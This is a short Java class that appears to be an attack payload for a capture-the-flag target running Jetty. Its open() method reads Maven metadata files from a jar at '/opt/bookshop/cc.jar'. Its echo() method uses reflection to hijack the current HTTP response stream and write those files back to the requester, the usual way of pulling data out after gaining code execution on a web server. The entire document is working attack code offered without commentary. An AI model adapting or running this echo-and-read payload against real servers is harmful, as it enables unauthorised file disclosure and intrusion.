import java.util.zip.*;
import java.nio.charset.StandardCharsets;

public class ReadPom {
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes(StandardCharsets.UTF_8));
    out.getClass().getMethod("flush").invoke(out);
  }
  public static void open() throws Exception {
    StringBuilder sb = new StringBuilder();
    try (ZipFile z = new ZipFile("/opt/bookshop/cc.jar")) {
      for (String n : new String[]{
        "META-INF/maven/ctf.blueshark/cc/pom.xml",
        "META-INF/maven/ctf.blueshark/cc/pom.properties"}) {
        sb.append("=== ").append(n).append(" ===\n");
        ZipEntry e = z.getEntry(n);
        if (e != null) sb.append(new String(z.getInputStream(e).readAllBytes(), StandardCharsets.UTF_8));
      }
    }
    echo(sb.toString());
  }
}
